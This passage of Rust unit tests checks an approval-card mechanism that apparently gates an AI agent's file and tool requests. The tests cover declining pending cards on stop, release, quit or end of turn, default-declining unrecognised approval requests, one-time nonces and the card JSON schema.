        assert_eq!(said.lock().unwrap().iter().filter(|s| *s == "No").count(), 5);
        assert_eq!(seen.lock().unwrap().iter().filter(|s| s.2 == Closed::Timeout).count(), 4);
        assert!(!a.answer(&first.nonce, 1, Decision::Chat, root.guard()), "taken once");
    }

    #[test]
    fn stop_release_quit_and_the_end_of_the_turn_decline_waiting_cards() {
        let root = Root::new();
        for why in [Closed::Stopped, Closed::Released, Closed::Quit, Closed::Ended] {
            let (a, seen) = approvals(CARD_TIMEOUT);
            let (one, k1) = ask(&a, &root, files(1, &[(&root.file("out.txt"), "write")]), &HashMap::new());
            let (two, k2) = ask(&a, &root, tool(2, json!({})), &HashMap::new());
            match why {
                Closed::Ended => a.end_turn(1),
                Closed::Stopped => a.stop(1),
                _ => a.close_all(why),
            }
            assert_eq!((only(&k1), only(&k2)), (grant_answer(&[]), json!({ "action": "decline" })), "{why:?}");
            let mut closed: Vec<String> = seen.lock().unwrap().iter().map(|(n, t, w)| { assert_eq!((*t, *w), (1, why)); n.clone() }).collect();
            let mut nonces = vec![card(one).nonce, card(two).nonce];
            closed.sort();
            nonces.sort();
            assert_eq!(closed, nonces, "{why:?}");
            assert_eq!(a.waiting(), 0);
        }
    }

    #[test]
    fn other_requests_are_declined_and_a_card_fits_the_schema() {
        let root = Root::new();
        let (a, _) = approvals(CARD_TIMEOUT);
        let (outcome, kept) = ask(&a, &root, json!({ "id": 1, "method": "item/commandExecution/requestApproval", "params": {} }), &HashMap::new());
        assert_eq!((outcome, only(&kept)), (Outcome::Answered, json!({ "decision": "decline" })));
        let c = card(ask(&a, &root, files(2, &[(&root.file("out.txt"), "write")]), &HashMap::new()).0);
        let shown = serde_json::to_value(&c).unwrap();
        assert_eq!(shown["kind"], "files");
        assert_eq!(shown["paths"], json!([{ "path": root.file("out.txt"), "access": "write" }]));
        assert!(shown.get("expiresInMs").is_some() && shown.get("nonce").is_some() && shown["turn"] == 1);
        let decision: Decision = serde_json::from_value(json!("chat")).unwrap();
        assert_eq!(decision, Decision::Chat);
        assert!(serde_json::from_value::<Decision>(json!("acceptForSession")).is_err(), "only the three answers");
    }
}
